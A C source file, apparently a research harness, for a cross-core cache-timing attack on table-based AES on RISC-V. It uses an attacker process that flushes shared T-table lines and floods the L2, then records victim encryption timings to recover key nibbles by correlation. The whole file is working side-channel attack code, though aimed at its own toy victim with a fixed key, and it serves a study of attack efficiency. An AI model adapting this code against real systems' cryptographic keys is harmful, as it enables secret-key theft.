/* FS-mode CROSS-CONTEXT Evict+Spec+Time -- RAW per-sample variant.
 *
 * This is the harness for the paper's actual metric (Figs 4/5): data efficiency
 * -- how many ciphertexts before the correct key-nibble guess wins a Pearson
 * correlation.  Unlike fs_xctx.c (which sweeps p0=0..255 and prints 256 class
 * MEANS), this feeds a stream of RANDOM plaintexts and prints EVERY per-trial
 * raw timing, so the host can replay the correlation-vs-#ciphertexts curve for
 * Evict+Time (K=0) vs Evict+Spec+Time (K>0).
 *
 * Setup is identical to fs_xctx.c: separate attacker (core 0) + victim (core 1)
 * over a MAP_SHARED mapping of Te0..Te3 + round keys; attacker cbo.flushes the
 * shared Te0 line (cross-core eviction); victim self-times with rdtime.  Spec
 * step (K>0): attacker runs an MSHR-flood on its own core while the victim
 * encrypts -> genuine cross-core L2 contention.
 *
 * Per sample we emit the four plaintext bytes that index Te0 in round 1
 * (in[0],in[4],in[8],in[12]) and the victim timing, so the host can model
 * "line-0 accessed" exactly and/or isolate byte 0.
 *
 * argv: [target_line (0..15)] [N_samples] [K_contention] [doflush] [seed]
 *   doflush=1 -> attack (flush target line); 0 -> benign (no flush)
 *   K=0 -> Evict+Time; K>0 -> Evict+Spec+Time (cross-core contention)
 *
 * Build: riscv64-linux-gnu-gcc -O2 -static -march=rv64gc_zicbom -mabi=lp64d \
 *          -D_GNU_SOURCE attack/src/fs_xctx_raw.c -o attack/bin/fs_xctx_raw
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <sched.h>
#include <unistd.h>
#include <sys/mman.h>
#include <sys/wait.h>

static inline uint64_t rdtime(void){ uint64_t t; asm volatile("rdtime %0":"=r"(t)); return t; }
static inline void flush(volatile void*p){ asm volatile("cbo.flush (%0)"::"r"(p):"memory"); }
static inline void fence(void){ asm volatile("fence rw,rw":::"memory"); }

static uint64_t rng;
static inline uint64_t xs(void){ rng^=rng<<13; rng^=rng>>7; rng^=rng<<17; return rng; }

static const uint8_t S[256] = {
0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16};
static const uint8_t Rcon[11]={0,1,2,4,8,16,32,64,128,0x1b,0x36};
static uint8_t xtime(uint8_t a){ return (uint8_t)((a<<1)^((a>>7)*0x1b)); }
static uint8_t mul(uint8_t a,uint8_t b){ uint8_t r=0; for(int i=0;i<8;i++){ if(b&1)r^=a; b>>=1; a=xtime(a);} return r; }

typedef struct {
    uint32_t Te0[256] __attribute__((aligned(64)));
    uint32_t Te1[256] __attribute__((aligned(64)));
    uint32_t Te2[256] __attribute__((aligned(64)));
    uint32_t Te3[256] __attribute__((aligned(64)));
    uint32_t rk[44];
    char _pad[256];
    volatile int   go;
    volatile int   done;
    volatile int   quit;
    volatile uint8_t pt[16];
    volatile uint64_t t_enc;
    volatile uint64_t vsink;
} shm_t;

static shm_t *g;

static void gen_tables(void){
    for(int x=0;x<256;x++){
        uint8_t s=S[x], s2=mul(s,2), s3=mul(s,3);
        g->Te0[x]=((uint32_t)s2<<24)|((uint32_t)s<<16)|((uint32_t)s<<8)|s3;
        g->Te1[x]=((uint32_t)s3<<24)|((uint32_t)s2<<16)|((uint32_t)s<<8)|s;
        g->Te2[x]=((uint32_t)s<<24)|((uint32_t)s3<<16)|((uint32_t)s2<<8)|s;
        g->Te3[x]=((uint32_t)s<<24)|((uint32_t)s<<16)|((uint32_t)s3<<8)|s2;
    }
}
static void key_expand(const uint8_t key[16]){
    uint32_t *rk=g->rk;
    for(int i=0;i<4;i++) rk[i]=((uint32_t)key[4*i]<<24)|((uint32_t)key[4*i+1]<<16)|((uint32_t)key[4*i+2]<<8)|key[4*i+3];
    for(int i=4;i<44;i++){ uint32_t t=rk[i-1];
        if(i%4==0){ t=(t<<8)|(t>>24);
            t=((uint32_t)S[(t>>24)&0xff]<<24)|((uint32_t)S[(t>>16)&0xff]<<16)|((uint32_t)S[(t>>8)&0xff]<<8)|S[t&0xff];
            t^=(uint32_t)Rcon[i/4]<<24; }
        rk[i]=rk[i-4]^t; }
}
static __attribute__((noinline)) void encrypt(const uint8_t in[16], uint8_t out[16]){
    const uint32_t *Te0=g->Te0,*Te1=g->Te1,*Te2=g->Te2,*Te3=g->Te3,*rk=g->rk;
    uint32_t s0,s1,s2,s3,t0,t1,t2,t3;
    s0=((uint32_t)in[0]<<24)|((uint32_t)in[1]<<16)|((uint32_t)in[2]<<8)|in[3];
    s1=((uint32_t)in[4]<<24)|((uint32_t)in[5]<<16)|((uint32_t)in[6]<<8)|in[7];
    s2=((uint32_t)in[8]<<24)|((uint32_t)in[9]<<16)|((uint32_t)in[10]<<8)|in[11];
    s3=((uint32_t)in[12]<<24)|((uint32_t)in[13]<<16)|((uint32_t)in[14]<<8)|in[15];
    s0^=rk[0];s1^=rk[1];s2^=rk[2];s3^=rk[3];
    for(int r=1;r<10;r++){
        t0=Te0[(s0>>24)]^Te1[(s1>>16)&0xff]^Te2[(s2>>8)&0xff]^Te3[s3&0xff]^rk[4*r+0];
        t1=Te0[(s1>>24)]^Te1[(s2>>16)&0xff]^Te2[(s3>>8)&0xff]^Te3[s0&0xff]^rk[4*r+1];
        t2=Te0[(s2>>24)]^Te1[(s3>>16)&0xff]^Te2[(s0>>8)&0xff]^Te3[s1&0xff]^rk[4*r+2];
        t3=Te0[(s3>>24)]^Te1[(s0>>16)&0xff]^Te2[(s1>>8)&0xff]^Te3[s2&0xff]^rk[4*r+3];
        s0=t0;s1=t1;s2=t2;s3=t3;
    }
    #define FR(a,b,c,d,k) ( ((uint32_t)S[(a>>24)]<<24)^((uint32_t)S[(b>>16)&0xff]<<16)^\
                            ((uint32_t)S[(c>>8)&0xff]<<8)^S[d&0xff] ^ k )
    t0=FR(s0,s1,s2,s3,rk[40]); t1=FR(s1,s2,s3,s0,rk[41]);
    t2=FR(s2,s3,s0,s1,rk[42]); t3=FR(s3,s0,s1,s2,rk[43]);
    out[0]=t0>>24;out[1]=t0>>16;out[2]=t0>>8;out[3]=t0;
    out[4]=t1>>24;out[5]=t1>>16;out[6]=t1>>8;out[7]=t1;
    out[8]=t2>>24;out[9]=t2>>16;out[10]=t2>>8;out[11]=t2;
    out[12]=t3>>24;out[13]=t3>>16;out[14]=t3>>8;out[15]=t3;
}

static void pin(int cpu){
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu,&set);
    sched_setaffinity(0,sizeof(set),&set);
}

static const uint8_t KEY[16]={0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15};

#define GBUF_BYTES (4u*1024*1024)
#define GSTRIDE    (64*5)
#define KMAX       600

int main(int argc,char**argv){
    int target_line=(argc>1)?atoi(argv[1]):0;
    int N          =(argc>2)?atoi(argv[2]):8000;
    int K          =(argc>3)?atoi(argv[3]):0; if(K>KMAX)K=KMAX;
    int doflush    =(argc>4)?atoi(argv[4]):1;
    uint64_t seed  =(argc>5)?strtoull(argv[5],0,0):0x12345678abcdefULL;

    g=mmap(NULL,sizeof(shm_t),PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
    if(g==MAP_FAILED){ perror("mmap"); return 1; }
    memset(g,0,sizeof(*g));
    gen_tables();
    key_expand(KEY);

    printf("FS_XCTX_RAW target_line=%d N=%d K=%d doflush=%d k0=0x%02x k0_hi=0x%x mode=%s seed=0x%llx (timer=rdtime,2proc)\n",
           target_line,N,K,doflush,KEY[0],KEY[0]>>4,
           !doflush? "BENIGN(no flush)" : (K? "ESt(flush+cross-core contention)":"Et baseline(flush)"),
           (unsigned long long)seed);
    printf("# columns: in0 in4 in8 in12 t_enc\n");
    fflush(stdout);

    pid_t pid=fork();
    if(pid<0){ perror("fork"); return 1; }

    if(pid==0){
        pin(1);
        volatile void *vtgt = (volatile uint8_t*)g->Te0 + target_line*64; (void)vtgt;
        uint8_t pt[16],ct[16];
        for(;;){
            while(!g->go && !g->quit) { }
            fence();
            if(g->quit) _exit(0);
            for(int i=0;i<16;i++) pt[i]=g->pt[i];
            fence();
            uint64_t a=rdtime();
            fence();
            encrypt(pt,ct);
            fence();
            uint64_t b=rdtime();
            g->t_enc = (b-a);
            uint64_t cs=0; for(int i=0;i<16;i++) cs=(cs<<3)^ct[i];
            g->vsink ^= cs;
            fence();
            g->go=0; g->done=1;
            fence();
        }
    }

    pin(0);
    rng=seed;
    volatile void *tgt = (volatile uint8_t*)g->Te0 + target_line*64;

    static uint8_t gbuf[GBUF_BYTES] __attribute__((aligned(64)));
    static uint64_t tmp[KMAX];
    for(unsigned i=0;i<GBUF_BYTES;i++) gbuf[i]=(uint8_t)i;
    volatile uint64_t gsink=0;

    for(int n=0;n<N;n++){
        uint8_t in0,in4,in8,in12;
        for(int i=0;i<16;i++) g->pt[i]=(uint8_t)xs();
        in0=g->pt[0]; in4=g->pt[4]; in8=g->pt[8]; in12=g->pt[12];
        if(doflush) flush(tgt);
        if(K){ for(int i=0;i<K;i++) flush(&gbuf[(size_t)i*GSTRIDE]); }
        fence();
        g->done=0;
        fence();
        g->go=1;
        fence();
        if(K){
            for(int i=0;i<K;i++) tmp[i]=gbuf[(size_t)i*GSTRIDE];
            uint64_t s=0; for(int i=0;i<K;i++) s^=tmp[i]; gsink^=s;
        }
        while(!g->done) { }
        fence();
        printf("%u %u %u %u %llu\n", in0,in4,in8,in12,(unsigned long long)g->t_enc);
    }
    fflush(stdout);
    g->quit=1; fence(); g->go=1; fence();
    int st; waitpid(pid,&st,0);
    printf("DONE gsink=%llu vsink=%llu\n",(unsigned long long)gsink,(unsigned long long)g->vsink);
    return 0;
}
